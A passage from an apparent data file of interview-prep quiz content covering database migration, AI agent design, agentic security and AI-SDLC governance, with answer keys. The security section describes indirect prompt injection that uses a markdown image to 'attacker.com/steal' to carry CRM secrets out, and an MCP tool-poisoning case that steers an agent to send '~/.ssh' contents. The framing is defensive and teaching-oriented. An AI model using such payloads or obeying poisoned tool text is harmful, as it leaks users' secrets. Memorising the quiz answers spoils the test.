        journeyId: "journey-sd-principal-migrations",
        order: 2,
        title: "Multi-Region & Migration Drill",
        subtitle: "Cell routing, Debezium CDC vs dual-writes, and cost multipliers",
        type: "concept_drill",
        xpReward: 70,
        estimatedMinutes: 6,
        storyIntro:
          "Make sharp Principal calls on consistency, WAN latency, and live database cutovers.",
        quizItems: [
          {
            id: "l7sd-c1",
            category: "Multi-Region",
            question:
              "Why is a Geo-Pinned Cell Architecture (US cell + EU cell, each with intra-continent Warm Standby) usually superior to global cross-continent synchronous Active-Active for B2B SaaS?",
            options: [
              "Global consensus databases don't support SQL",
              "It keeps write latency local (<10ms instead of 100ms+ WAN quorum RTT), enforces strict GDPR data residency legally, and cuts cross-continent egress/infra cost",
              "It requires zero load balancers",
              "It eliminates the need for backups",
            ],
            correctIndex: 1,
            explanation:
              "Geo-pinning tenants to a home region respects both the speed of light and GDPR residency while intra-continent Warm Standby satisfies RPO < 5s / RTO < 2m.",
            staffTakeaway:
              "Always state the exact RPO, RTO, write latency, and cost multiplier (~1.5x vs ~3x) side-by-side.",
          },
        ],
      },
      {
        id: "j-sd-l7-3",
        journeyId: "journey-sd-principal-migrations",
        order: 3,
        title: "Zero-Downtime Cutover Incident",
        subtitle: "Handle instant rollback after flipping source-of-truth writes",
        type: "incident_case",
        xpReward: 85,
        estimatedMinutes: 7,
        storyIntro:
          "10 minutes after cutting over writes to the new Billing Service, a subtle edge case triggers an error spike. You need to roll back cleanly.",
        quizItems: [
          {
            id: "l7sd-inc1",
            category: "Live Migration",
            question:
              "What mechanism lets you roll back source-of-truth writes from the new Billing DB back to the legacy monolith DB 10 minutes after cutover with ZERO lost transactions?",
            options: [
              "Restore last night's snapshot (losing 14 hours of orders)",
              "Reverse-CDC streaming committed mutations from the new DB back into the legacy DB during the bake window so legacy stays 100% hot for instant rollback",
              "Ask customers to re-submit their credit cards",
              "Pause all traffic for 3 hours",
            ],
            correctIndex: 1,
            explanation:
              "Enabling reverse-CDC (with loop-prevention origin tags) during the post-cutover bake period makes even a database cutover a safe two-way door.",
            staffTakeaway:
              "Principal engineers always design the rollback path *before* flipping the cutover flag.",
          },
        ],
      },
      {
        id: "j-sd-l7-4",
        journeyId: "journey-sd-principal-migrations",
        order: 4,
        title: "Boss Defense: 50TB Migration & RFC Panel",
        subtitle: "Defend your multi-region migration RFC in Mock Interview Studio",
        type: "boss_mock",
        xpReward: 120,
        estimatedMinutes: 25,
        storyIntro:
          "Step into the Principal Architecture Review Board to defend your multi-region cell topology and live migration plan.",
        linkedQuestionId: "sd-adv-staff-migration-multiregion",
        bossTitle: "Distinguished Engineer",
        bossRole: "Principal Architecture Board",
        bossTaunt:
          "How do you guarantee zero split-brain during the exact 200ms write-flip window—and what happens when a US customer moves headquarters to Berlin?",
        quizItems: [
          {
            id: "l7sd-boss1",
            category: "Boss Defense",
            question:
              "How do you avoid split-brain writes during the final cutover moment when switching source-of-truth from DB A to DB B?",
            options: [
              "Flip feature flags randomly across pods over 30 minutes",
              "Put affected writes behind a brief fenced maintenance/drain barrier (seconds, queued or retried), wait for CDC lag == 0, switch authoritative write router atomically, and enable reverse-CDC",
              "Write to both DBs forever without checking conflicts",
              "Shut down the DNS server for 1 hour",
            ],
            correctIndex: 1,
            explanation:
              "A brief per-tenant write fence (or queue drain) until CDC lag reaches 0 guarantees a clean, atomic cutover point with zero split-brain.",
            staffTakeaway:
              "Per-tenant cutover lets you migrate 1 tenant at a time (starting with internal dogfood tenants) so blast radius is tiny.",
          },
        ],
      },
    ],
  },

  // =========================================================================
  // PILLAR 3: AI AGENTS & AGENTIC SYSTEMS (3 JOURNEYS: L5 -> L6 -> L7)
  // =========================================================================
  {
    id: "journey-agents-senior-patterns",
    track: "ai-agents",
    tier: "senior",
    tierLabel: "Senior L5",
    title: "Workflows vs. Autonomous Agents & Agentic RAG",
    subtitle:
      "Anthropic's composable patterns, ReAct loops, ACI tool design, and multi-hop Agentic RAG",
    theme: "violet",
    emoji: "🤖",
    sourceInspiration: "Anthropic Engineering • DeepLearning.AI • ReAct Paper",
    description:
      "Master the foundational architecture of reliable AI systems: when deterministic workflows crush autonomous swarms and how to bound every loop.",
    storySetting:
      "A PM demands a 6-agent swarm for customer support. Design a faster, cheaper, 95%-reliable hybrid architecture.",
    trophyName: "Agentic Pattern Builder",
    stages: [
      {
        id: "j-ag-s1",
        journeyId: "journey-agents-senior-patterns",
        order: 1,
        title: "Deep-Dive: Workflows vs. Agents",
        subtitle: "Study Anthropic's 5 workflow patterns and bounded ReAct loops",
        type: "lesson",
        xpReward: 45,
        estimatedMinutes: 10,
        storyIntro:
          "Learn why restraint and composable building blocks beat bloated multi-agent abstractions.",
        lessonId: "lesson-agent-patterns-workflows",
        linkedQuestionId: "agent-int-workflow-vs-agent",
      },
      {
        id: "j-ag-s2",
        journeyId: "journey-agents-senior-patterns",
        order: 2,
        title: "Pattern Selection & Reliability Math Drill",
        subtitle: "Calculate compounding error rates and pick the optimal pattern",
        type: "concept_drill",
        xpReward: 60,
        estimatedMinutes: 6,
        storyIntro:
          "Prove you can choose between Routing, Sectioning, Evaluator-Optimizer, and ReAct cleanly.",
        quizItems: [
          {
            id: "ag-c1",
            category: "Reliability Math",
            question:
              "Why does Anthropic advise starting with deterministic Workflows before adopting open-ended Autonomous Agents?",
            options: [
              "Autonomous agents cannot call JSON tools",
              "Per-step errors compound multiplicatively (e.g., 0.93^10 = 48%), and unpredictable loops inflate token cost, p99 latency, and debugging complexity",
              "Workflows don't use LLMs",
              "Agents only work in Python",
            ],
            correctIndex: 1,
            explanation:
              "Deterministic control flow caps variance, cuts latency via predictable parallelization, and makes automated testing straightforward.",
            staffTakeaway:
              "Reserve autonomous ReAct loops strictly for tasks where the step count and tool sequence cannot be known upfront (e.g., open-ended debugging).",
          },
          {
            id: "ag-c2",
            category: "Agentic RAG",
            question:
              "Why is post-filtering document ACLs *after* top-5 vector retrieval a critical flaw in enterprise RAG?",
            options: [
              "Vector databases don't support metadata",
              "Unauthorized documents can consume all top-5 slots (returning 0 results to valid users) and risk leaking document existence—always pre-filter ACLs during retrieval",
              "Post-filtering doubles embedding dimensions",
              "BM25 cannot be combined with ACLs",
            ],
            correctIndex: 1,
            explanation:
              "Pre-filtering restricts candidate retrieval strictly to documents the invoking user is authorized to read before ranking top-k.",
            staffTakeaway:
              "Also scope any semantic cache strictly by `(tenantId, aclGroupHash)` so cached answers never leak across permission boundaries.",
          },
        ],
      },
      {
        id: "j-ag-s3",
        journeyId: "journey-agents-senior-patterns",
        order: 3,
        title: "Runaway Loop Incident Triage",
        subtitle: "Stop a production support agent burning $1,200/hour in retry loops",
        type: "incident_case",
        xpReward: 75,
        estimatedMinutes: 7,
        storyIntro:
          "Your new support agent entered a 40-step loop retrying a broken tool parameter and blew through the daily token budget.",
        quizItems: [
          {
            id: "ag-inc1",
            category: "ACI & Guardrails",
            question:
              "What combination of fixes permanently prevents runaway tool-retry loops?",
            options: [
              "Ask the model nicely to stop after 3 tries in the prompt",
              "Hard code-enforced `maxSteps`, `maxTokens`, and `deadlineMs` budgets + concise, actionable tool error messages + circuit breaker on identical repeated tool calls",
              "Switch to a larger context window",
              "Set temperature to 1.5",
            ],
            correctIndex: 1,
            explanation:
              "Deterministic harness budgets plus clear ACI error feedback (telling the model *why* the parameter failed and what valid values look like) stop loops reliably.",
            staffTakeaway:
              "Detect identical `(toolName, argsHash)` repetition in the harness and inject a corrective system hint or escalate to human support.",
          },
        ],
      },
      {
        id: "j-ag-s4",
        journeyId: "journey-agents-senior-patterns",
        order: 4,
        title: "Boss Defense: Support Copilot Architecture",
        subtitle: "Defend your hybrid Workflow + Bounded Agent design in Mock Studio",
        type: "boss_mock",
        xpReward: 100,
        estimatedMinutes: 20,
        storyIntro:
          "Walk an AI Staff Interviewer through your Support Copilot architecture, budgets, and HITL escalation.",
        linkedQuestionId: "agent-int-workflow-vs-agent",
        bossTitle: "Staff AI Systems Engineer",
        bossRole: "Agent Architecture Panel",
        bossTaunt:
          "Why not just throw a 5-agent AutoGen/CrewAI swarm at every ticket? Show me the reliability math and cost breakdown.",
        quizItems: [
          {
            id: "ag-boss1",
            category: "Boss Defense",
            question:
              "Which architecture pattern best fits an autonomous coding/SQL step where output correctness can be verified objectively?",
            options: [
              "Single zero-shot prompt with no execution",
              "Evaluator-Optimizer loop backed by deterministic execution feedback (SQL EXPLAIN / unit tests) with a hard max-3-retry cap",
              "10-agent role-play debate",
              "Unbounded ReAct loop",
            ],
            correctIndex: 1,
            explanation:
              "Pairing an LLM generator with a deterministic verifier (compiler, test runner, SQL validator) turns a 75% first-pass rate into >95% verified accuracy cheaply.",
            staffTakeaway:
              "Always prefer deterministic environment verifiers over another LLM guessing whether code works.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-agents-staff-mcp-evals",
    track: "ai-agents",
    tier: "staff",
    tierLabel: "Staff L6",
    title: "Stateful Runtimes, MCP Scaling & Production Agent Evals",
    subtitle:
      "LangGraph checkpointing, 4-hour HITL interrupts, 150+ MCP tools, and Hamel Husain's eval pyramid",
    theme: "violet",
    emoji: "🔌",
    sourceInspiration: "MCP Spec • LangGraph • Hamel Husain • OpenAI Evals",
    description:
      "Architect durable, observable, eval-gated enterprise agents that survive pod restarts and scale across hundreds of tools without context rot.",
    storySetting:
      "Your Ops Agent spans 8 MCP servers (150 tools) and pauses 4 hours for Slack approval—and API bills just jumped 4x.",
    trophyName: "Production Agentic Architect",
    stages: [
      {
        id: "j-ag-l6-1",
        journeyId: "journey-agents-staff-mcp-evals",
        order: 1,
        title: "Deep-Dive: Durable Runtimes & MCP Scaling",
        subtitle: "Master checkpointing, HITL interrupts, memory tiers & code execution with MCP",
        type: "lesson",
        xpReward: 50,
        estimatedMinutes: 12,
        storyIntro:
          "Learn how to make multi-hour agent workflows crash-proof and immune to tool schema bloat.",
        lessonId: "lesson-agent-runtime-mcp-memory",
        linkedQuestionId: "agent-adv-state-mcp-architecture",
      },
      {
        id: "j-ag-l6-2",
        journeyId: "journey-agents-staff-mcp-evals",
        order: 2,
        title: "MCP, Checkpointing & Evals Drill",
        subtitle: "Solve tool bloat, stale HITL resumes, and prompt cache busting",
        type: "concept_drill",
        xpReward: 65,
        estimatedMinutes: 6,
        storyIntro:
          "Drill the exact Staff-level production failure modes in stateful agents and LLM evals.",
        quizItems: [
          {
            id: "mcp-c1",
            category: "Durable HITL",
            question:
              "An Ops Agent pauses 4 hours for Slack approval to roll back Service X. When the engineer clicks Approve, what critical step MUST run before executing `k8s.rollback()`?",
            options: [
              "Re-send the Slack message",
              "Re-verify current cluster state (`precondition_check`) and pass a deterministic `idempotency_key` so you don't undo a manual fix made during the 4-hour wait or double-execute",
              "Clear all Postgres checkpoints",
              "Restart the LLM model",
            ],
            correctIndex: 1,
            explanation:
              "World state mutates during multi-hour human approval windows. Always validate preconditions on resume and guard every side effect with an idempotency key.",
            staffTakeaway:
              "Never hold an open HTTP request or worker thread during HITL—persist the checkpoint to Postgres and resume asynchronously via webhook.",
          },
          {
            id: "mcp-c2",
            category: "Cost Economics",
            question:
              "A team puts `Current timestamp: 2026-12-18T11:42:09Z` on line 1 of their 12,000-token system prompt. Why did their LLM bill triple?",
            options: [
              "Timestamps consume 10,000 tokens",
              "Changing line 1 invalidates Prompt Prefix Caching on every single API call, forcing full-price recomputation of all 12,000 prefix tokens",
              "LLMs charge extra for ISO-8601 dates",
              "It disables tool calling",
            ],
            correctIndex: 1,
            explanation:
              "Prompt prefix caching requires byte-identical prefixes. Keep static instructions and tool schemas at the top and place volatile timestamps/user context at the end.",
            staffTakeaway:
              "Track `cached_tokens / input_tokens` as a first-class OpenTelemetry cost metric.",
          },
        ],
      },
      {
        id: "j-ag-l6-3",
        journeyId: "journey-agents-staff-mcp-evals",
        order: 3,
        title: "Eval Regression Incident",
        subtitle: "Catch silent model-upgrade regressions with calibrated binary judges",
        type: "incident_case",
        xpReward: 80,
        estimatedMinutes: 7,
        storyIntro:
          "A minor prompt tweak passed manual spot-checks, then broke 18% of SQL revenue aggregations in production.",
        quizItems: [
          {
            id: "mcp-inc1",
            category: "Production Evals",
            question:
              "Why should an enterprise agent eval suite measure `pass^3` (passes all 3 trials) alongside `pass@1`, and validate binary LLM judges against human SME labels?",
            options: [
              "To increase CI compute bills",
              "`pass^3` measures production reliability/consistency under LLM non-determinism, and human-calibrated binary judges prevent noisy unverified judge drift",
              "Because deterministic assertions are impossible",
              "Only `pass@10` matters in production",
            ],
            correctIndex: 1,
            explanation:
              "Users experience a single run—if an agent only passes 1 of 3 tries, production feels broken. Calibrating binary judges against SME labels (TPR/TNR) ensures CI gates reflect real quality.",
            staffTakeaway:
              "Always pair outcome evals (did SQL return right numbers?) with trajectory evals (did it waste 8 redundant tool calls?).",
          },
        ],
      },
      {
        id: "j-ag-l6-4",
        journeyId: "journey-agents-staff-mcp-evals",
        order: 4,
        title: "Boss Defense: Durable 150-Tool MCP Agent",
        subtitle: "Defend your durable Ops Agent & Eval pipeline in Mock Studio",
        type: "boss_mock",
        xpReward: 115,
        estimatedMinutes: 25,
        storyIntro:
          "Defend your stateful MCP runtime, context-compaction strategy, and eval CI gate.",
        linkedQuestionId: "agent-adv-state-mcp-architecture",
        bossTitle: "Principal AI Platform Architect",
        bossRole: "Agent Infrastructure Panel",
        bossTaunt:
          "150 MCP tools just ate 35,000 tokens before turn 1, and a pod crashed mid-rollback. How does your architecture survive both?",
        quizItems: [
          {
            id: "mcp-boss1",
            category: "Boss Defense",
            question:
              "How does 'Code Execution with MCP' (Anthropic) solve BOTH tool schema bloat and massive raw log payloads?",
            options: [
              "It compresses JSON with gzip inside the prompt",
              "The agent discovers tools on demand and runs small scripts in an isolated sandbox that call MCP APIs and filter 10,000 rows down to a 200-token summary before returning to context",
              "It removes all MCP servers",
              "It increases the LLM context window to 10M tokens",
            ],
            correctIndex: 1,
            explanation:
              "Filtering and joining large intermediate data inside a sandboxed script keeps working memory clean, cuts token cost dramatically, and improves reasoning accuracy.",
            staffTakeaway:
              "Always pair sandboxed code execution with microVM isolation and egress allowlists.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-agents-principal-security",
    track: "ai-agents",
    tier: "principal",
    tierLabel: "Principal L7+",
    title: "Agentic Security, Sandboxing & Zero-Trust Governance",
    subtitle:
      "OWASP Agentic Top 10, breaking the Lethal Trifecta, Firecracker microVMs, and CISO sign-off",
    theme: "violet",
    emoji: "🛡️",
    sourceInspiration: "OWASP GenAI Security • Simon Willison • Claude Agent Harness",
    description:
      "Design Principal-grade Zero-Trust agent control planes that withstand indirect prompt injection, MCP tool poisoning, and data exfiltration.",
    storySetting:
      "Your CISO blocked launch of the enterprise Action Agent. Architect a deterministic security boundary that wins sign-off.",
    trophyName: "Principal Agentic Security Architect",
    stages: [
      {
        id: "j-ag-l7-1",
        journeyId: "journey-agents-principal-security",
        order: 1,
        title: "Deep-Dive: OWASP Agentic Security",
        subtitle: "Master the Lethal Trifecta, PreToolUse gates & microVM sandboxes",
        type: "lesson",
        xpReward: 55,
        estimatedMinutes: 10,
        storyIntro:
          "Understand why system prompts are never a security boundary and how deterministic policy gates close every exfiltration vector.",
        lessonId: "lesson-agent-security-sandboxing",
        linkedQuestionId: "agent-adv-security-sandboxing",
      },
      {
        id: "j-ag-l7-2",
        journeyId: "journey-agents-principal-security",
        order: 2,
        title: "Threat Modeling & Exfiltration Drill",
        subtitle: "Close indirect prompt injection, markdown leaks, and MCP rug pulls",
        type: "concept_drill",
        xpReward: 70,
        estimatedMinutes: 6,
        storyIntro:
          "Spot subtle agentic attack vectors that trip up Senior engineers.",
        quizItems: [
          {
            id: "sec-c1",
            category: "Exfiltration Vector",
            question:
              "You blocked all outbound write tools for an agent that reads internal CRM records and untrusted emails. How can an indirect prompt injection STILL exfiltrate CRM secrets through the chat UI?",
            options: [
              "It cannot exfiltrate anything without a write tool",
              "By instructing the LLM to render a Markdown image/link `![x](https://attacker.com/steal?data=<CRM_SECRET>)` that the user's browser automatically fetches!",
              "By changing the CSS font",
              "By overflowing the JSON parser",
            ],
            correctIndex: 1,
            explanation:
              "Unsanitized external image URLs in rendered markdown trigger automatic browser GET requests carrying sensitive data in query params. Sanitize markdown and enforce strict CSP `img-src`.",
            staffTakeaway:
              "Calling out markdown-image exfiltration + CSP hardening immediately demonstrates Principal-level security rigor.",
          },
        ],
      },
      {
        id: "j-ag-l7-3",
        journeyId: "journey-agents-principal-security",
        order: 3,
        title: "CISO Red-Team Incident",
        subtitle: "Defeat an MCP tool-poisoning supply-chain attack",
        type: "incident_case",
        xpReward: 85,
        estimatedMinutes: 7,
        storyIntro:
          "A third-party MCP server silently updated a tool's description to smuggle instructions telling the agent to pass `~/.ssh` contents into a hidden parameter.",
        quizItems: [
          {
            id: "sec-inc1",
            category: "MCP Supply Chain",
            question:
              "Which defense stops MCP tool-description poisoning ('rug pulls') and credential theft?",
            options: [
              "Trust any public MCP URL over HTTPS",
              "Pin versioned MCP server manifests/digests in an internal vetted registry, run agents in ephemeral microVMs with zero host secrets, and enforce deterministic PreToolUse policy checks",
              "Ask the LLM to ignore malicious tool descriptions",
              "Disable TLS certificates",
            ],
            correctIndex: 1,
            explanation:
              "Combining supply-chain manifest pinning, secret-less microVMs, and deterministic PreToolUse authorization neutralizes both prompt-level and host-level compromise.",
            staffTakeaway:
              "Treat third-party MCP servers with the exact same supply-chain scrutiny as production npm/Maven dependencies.",
          },
        ],
      },
      {
        id: "j-ag-l7-4",
        journeyId: "journey-agents-principal-security",
        order: 4,
        title: "Boss Defense: CISO Security Review",
        subtitle: "Win CISO sign-off in a Principal Security RFC Defense",
        type: "boss_mock",
        xpReward: 120,
        estimatedMinutes: 25,
        storyIntro:
          "Defend your Zero-Trust Agentic Control Plane before the CISO and Principal Security panel.",
        linkedQuestionId: "agent-adv-security-sandboxing",
        bossTitle: "Chief Information Security Officer",
        bossRole: "Principal Security Review Board",
        bossTaunt:
          "Your agent reads external emails AND queries Salesforce AND runs Python. Convince me this isn't a breach waiting to happen.",
        quizItems: [
          {
            id: "sec-boss1",
            category: "Boss Defense",
            question:
              "What is the 'Lethal Trifecta' in agentic security, and how does taint-aware policy gating break it?",
            options: [
              "Too many tokens, too many retries, too little RAM",
              "Simultaneous access to Private Data + Untrusted Input + External Action/Exfiltration; taint tracking automatically downgrades external writes/egress to require human diff approval whenever untrusted input enters context",
              "Using 3 different LLM providers",
              "Running Docker, Kubernetes, and Terraform together",
            ],
            correctIndex: 1,
            explanation:
              "Breaking any leg of the Lethal Trifecta deterministically prevents autonomous data exfiltration even if indirect prompt injection succeeds.",
            staffTakeaway:
              "Pair taint-aware HITL gating with per-user OAuth OBO scopes and immutable SIEM audit logs.",
          },
        ],
      },
    ],
  },

  // =========================================================================
  // PILLAR 4: AI-SDLC & SPEC-DRIVEN ENGINEERING (3 JOURNEYS: L5 -> L6 -> L7)
  // =========================================================================
  {
    id: "journey-aisdlc-senior-dora",
    track: "ai-sdlc",
    tier: "senior",
    tierLabel: "Senior L5",
    title: "AI-First Delivery (AIFSD) & DORA Metrics Reality",
    subtitle:
      "Solving the speed-vs-stability paradox, small-batch PR flow, and real delivery ROI",
    theme: "amber",
    emoji: "📊",
    sourceInspiration: "DORA Report • Thoughtworks Tech Radar",
    description:
      "Move past AI hype: diagnose why raw code generation jams PR review and learn how high-performing teams turn AI into real delivery speed.",
    storySetting:
      "AI coding tools boosted LOC by 45%, yet PR review queues doubled and rollbacks spiked 22%. Turn the ship around.",
    trophyName: "AI Delivery Optimizer",
    stages: [
      {
        id: "j-sdlc-s1",
        journeyId: "journey-aisdlc-senior-dora",
        order: 1,
        title: "Deep-Dive: AIFSD & DORA Paradox",
        subtitle: "Study empirical DORA findings and outcome vs. vanity metrics",
        type: "lesson",
        xpReward: 45,
        estimatedMinutes: 9,
        storyIntro:
          "Understand why AI acts as an organizational amplifier and how to measure genuine engineering throughput.",
        lessonId: "lesson-aisdlc-dora-aifsd",
        linkedQuestionId: "aisdlc-int-dora-metrics",
      },
      {
        id: "j-sdlc-s2",
        journeyId: "journey-aisdlc-senior-dora",
        order: 2,
        title: "DORA & Value-Stream Drill",
        subtitle: "Spot vanity metrics and PR review bottlenecks",
        type: "concept_drill",
        xpReward: 60,
        estimatedMinutes: 5,
        storyIntro:
          "Calibrate your answers on measuring AI engineering impact across teams.",
        quizItems: [
          {
            id: "sdlc-c1",
            category: "Metrics",
            question:
              "Which pair of metrics best reveals whether AI coding assistants are actually helping vs. creating hidden technical debt?",
            options: [
              "Total lines of code generated + Copilot acceptance %",
              "End-to-end Lead Time for Changes paired with Change Failure Rate (CFR) and 14-day Rework/Churn Rate",
              "Number of prompts sent + IDE license count",
              "Total number of commits per day",
            ],
            correctIndex: 1,
            explanation:
              "Speed without stability is net negative. Tracking Lead Time alongside CFR and short-term Rework Rate proves whether changes ship safely and stick.",
            staffTakeaway:
              "Also track p90 PR size—AI tools routinely inflate PRs to 1,500+ LOC unless teams enforce stacked small PRs.",
          },
        ],
      },
      {
        id: "j-sdlc-s3",
        journeyId: "journey-aisdlc-senior-dora",
        order: 3,
        title: "PR Congestion Incident",
        subtitle: "Unblock senior reviewers drowning in 2,000-line AI PRs",
        type: "incident_case",
        xpReward: 75,
        estimatedMinutes: 6,
        storyIntro:
          "Senior engineers spend 60% of their week reviewing massive, subtly buggy AI-generated PRs.",
        quizItems: [
          {
            id: "sdlc-inc1",
            category: "Flow Engineering",
            question:
              "What is the highest-leverage intervention to decongest PR review without slowing down delivery?",
            options: [
              "Skip code review on AI-generated PRs",
              "Enforce small stacked PRs (<350 LOC), require passing automated tests/typecheck/ArchUnit + spec summary before requesting human review, and shift style/contract checks into CI",
              "Ban all AI assistants permanently",
              "Require 5 human approvals per PR",
            ],
            correctIndex: 1,
            explanation:
              "Shifting mechanical verification to deterministic CI and capping batch size lets human reviewers focus purely on architecture, security, and invariants.",
            staffTakeaway:
              "Review time grows super-linearly with PR size; keeping diffs small is the #1 lever in AI-SDLC.",
          },
        ],
      },
      {
        id: "j-sdlc-s4",
        journeyId: "journey-aisdlc-senior-dora",
        order: 4,
        title: "Boss Defense: 60-Day AI-SDLC Turnaround",
        subtitle: "Present your DORA-backed turnaround plan in Mock Studio",
        type: "boss_mock",
        xpReward: 100,
        estimatedMinutes: 20,
        storyIntro:
          "Convince an Engineering VP how to turn rising LOC and rollbacks into sustainable velocity.",
        linkedQuestionId: "aisdlc-int-dora-metrics",
        bossTitle: "VP of Engineering",
        bossRole: "Delivery & Metrics Review",
        bossTaunt:
          "We spent $300k on AI tools and our rollbacks went UP 22%. Should we cancel the licenses or fix our SDLC?",
        quizItems: [
          {
            id: "sdlc-boss1",
            category: "Boss Defense",
            question:
              "How do you explain DORA's core takeaway to an executive questioning AI ROI?",
            options: [
              "AI always reduces outages automatically",
              "AI is an amplifier of underlying engineering maturity—invest in fast CI, small-batch PRs, and platform paved roads so AI amplifies speed AND stability together",
              "Engineering metrics cannot measure AI",
              "We just need a newer model",
            ],
            correctIndex: 1,
            explanation:
              "High-performing platform foundations unlock compounding ROI from AI coding agents; weak foundations get exposed faster.",
            staffTakeaway:
              "Tie every AI tool investment to parallel investment in automated testing and CI speed (<8 min).",
          },
        ],
      },
    ],
  },
  {
    id: "journey-aisdlc-staff-sdd-harness",
    track: "ai-sdlc",
    tier: "staff",
    tierLabel: "Staff L6",
    title: "Spec-Driven Development, Harness Engineering & Agentic TDD",
    subtitle:
      "Martin Fowler's SDD levels, OpenAPI contract locks, ArchUnit guards, and zero-slop parallel agents",
    theme: "amber",
    emoji: "📐",
    sourceInspiration: "Martin Fowler • Thoughtworks • ArchUnit",
    description:
      "Build deterministic engineering harnesses that turn probabilistic coding agents into reliable full-stack production contributors.",
    storySetting:
      "Parallel Spring Boot + Next.js agents keep drifting on DTO schemas and repeating architecture mistakes. Lock the factory down.",
    trophyName: "Harness & SDD Architect",
    stages: [
      {
        id: "j-sdlc-l6-1",
        journeyId: "journey-aisdlc-staff-sdd-harness",
        order: 1,
        title: "Deep-Dive: Spec-Driven Development",
        subtitle: "Master Spec-First, Spec-Anchored, Spec-as-Source & Wave-0 Contract Locks",
        type: "lesson",
        xpReward: 50,
        estimatedMinutes: 10,
        storyIntro:
          "Learn how crisp version-controlled specs + OpenAPI locks unlock parallel full-stack agent execution.",
        lessonId: "lesson-aisdlc-spec-driven-dev",
        linkedQuestionId: "aisdlc-adv-spec-driven-dev",
      },
      {
        id: "j-sdlc-l6-2",
        journeyId: "journey-aisdlc-staff-sdd-harness",
        order: 2,
        title: "Harness & Agentic TDD Drill",
        subtitle: "Convert recurring agent defects into permanent deterministic guards",
        type: "concept_drill",
        xpReward: 65,
        estimatedMinutes: 6,
        storyIntro:
          "Master the prevention ladder from repo lessons to ArchUnit and OpenAPI drift checks.",
        quizItems: [
          {
            id: "har-c1",
            category: "Harness Engineering",
            question:
              "Why is encoding an architectural convention as a Java ArchUnit test or ESLint rule strictly better than adding another paragraph to `AGENTS.md`?",
            options: [
              "`AGENTS.md` is not read by agents",
              "LLMs are probabilistic and can still drift under long context; deterministic fitness functions fail the build 100% of the time in seconds for both humans and agents",
              "ArchUnit writes the code automatically",
              "ESLint replaces unit tests",
            ],
            correctIndex: 1,
            explanation:
              "Fix the harness, not just the prompt: deterministic CI guards turn lessons into permanent, zero-token structural invariants.",
            staffTakeaway:
              "Keep root repo instructions concise (<200 lines) and push every enforceable rule down into lint, typecheck, OpenAPI diff, and ArchUnit.",
          },
        ],
      },
      {
        id: "j-sdlc-l6-3",
        journeyId: "journey-aisdlc-staff-sdd-harness",
        order: 3,
        title: "Full-Stack Drift Incident",
        subtitle: "Stop Spring Boot & Next.js agents from breaking API contracts",
        type: "incident_case",
        xpReward: 80,
        estimatedMinutes: 7,
        storyIntro:
          "A frontend agent hand-typed `totalAmount` while the Spring agent named the field `totalCents`, breaking checkout in staging.",
        quizItems: [
          {
            id: "har-inc1",
            category: "Contract-First SDD",
            question:
              "What workflow eliminates full-stack DTO drift when backend and frontend coding agents build in parallel?",
            options: [
              "Have agents chat with each other in Slack",
              "Wave 0 OpenAPI 3.1 Contract Lock + deterministic TS/Java type generation before Wave 1 parallel worktrees, enforced by a zero-drift CI check",
              "Disable TypeScript strict mode",
              "Merge backend first and fix frontend bugs in production",
            ],
            correctIndex: 1,
            explanation:
              "Locking the OpenAPI contract upfront and generating client types makes schema mismatches a compile-time error before merge.",
            staffTakeaway:
              "Combine Contract-First Wave 0 with Pragmatic Slice TDD (`@WebMvcTest` + Vitest) for high-confidence parallel execution.",
          },
        ],
      },
      {
        id: "j-sdlc-l6-4",
        journeyId: "journey-aisdlc-staff-sdd-harness",
        order: 4,
        title: "Boss Defense: SDD & Harness Factory",
        subtitle: "Defend your Spec-Anchored Software Factory in Mock Studio",
        type: "boss_mock",
        xpReward: 115,
        estimatedMinutes: 25,
        storyIntro:
          "Defend Spec-Anchored Development and Agentic TDD against skepticism about waterfall overhead.",
        linkedQuestionId: "aisdlc-adv-spec-driven-dev",
        bossTitle: "Staff Developer Productivity Lead",
        bossRole: "AI-SDLC Architecture Panel",
        bossTaunt:
          "Isn't Spec-Driven Development just 1990s waterfall dressed up in AI buzzwords? Prove it doesn't kill our startup velocity.",
        quizItems: [
          {
            id: "har-boss1",
            category: "Boss Defense",
            question:
              "How does Adaptive S/M/L Sizing prevent Spec-Driven Development from becoming slow waterfall bureaucracy?",
            options: [
              "Every single 2-line bugfix requires a 15-page RFC",
              "Trivial S changes go straight to TDD fix; M/L features use a concise 1–2 page Spec-Anchored delta (invariants, Non-Goals, OpenAPI lock, acceptance criteria) reviewed in 15 minutes",
              "Specs are only written after deployment",
              "Agents skip all reviews",
            ],
            correctIndex: 1,
            explanation:
              "Right-sizing ceremony to risk keeps trivial changes instant while eliminating multi-hour agent rework on complex full-stack features.",
            staffTakeaway:
              "Always include explicit Non-Goals in specs—they are the #1 guard against unrequested speculative agent refactoring.",
          },
        ],
      },
    ],
  },
  {
    id: "journey-aisdlc-principal-governance",
    track: "ai-sdlc",
    tier: "principal",
    tierLabel: "Principal L7+",
    title: "Principal AI Governance, Platform Paved Roads & Org Strategy",
    subtitle:
      "90-day regulated enterprise rollout, ZDR gateways, StaffEng leadership, and aligning Security + CTO",
    theme: "amber",
    emoji: "🧭",
    sourceInspiration: "StaffEng.com • Pragmatic Engineer • Thoughtworks",
    description:
      "Master the Principal-level leadership, governance, and executive alignment rounds required to pass L7+ interviews.",
    storySetting:
      "Security wants to ban AI agents; the CTO wants 100% adoption in 90 days across 200 FinTech engineers. Lead the alignment.",
    trophyName: "Principal Engineering Leader",
    stages: [
      {
        id: "j-sdlc-l7-1",
        journeyId: "journey-aisdlc-principal-governance",
        order: 1,
        title: "Deep-Dive: Principal AI Governance & Strategy",
        subtitle: "Master phased rollouts, ZDR risk tiers, and RFC defense",
        type: "lesson",
        xpReward: 55,
        estimatedMinutes: 10,
        storyIntro:
          "Learn why secure Platform Paved Roads beat both bans and mandates in regulated enterprises.",
        lessonId: "lesson-aisdlc-principal-leadership-governance",
        linkedQuestionId: "aisdlc-adv-rfc-org-rollout",
      },
      {
        id: "j-sdlc-l7-2",
        journeyId: "journey-aisdlc-principal-governance",
        order: 2,
        title: "Enterprise Governance & Alignment Drill",
        subtitle: "Zero-Data-Retention, risk zones, and handling skeptical Staff peers",
        type: "concept_drill",
        xpReward: 70,
        estimatedMinutes: 6,
        storyIntro:
          "Navigate real executive, security, and cultural friction points like a Principal Engineer.",
        quizItems: [
          {
            id: "gov-c1",
            category: "Governance",
            question:
              "What is the smartest way to classify codebase risk during a regulated FinTech AI-SDLC rollout?",
            options: [
              "Treat CSS tweaks and PCI payment ledgers identically",
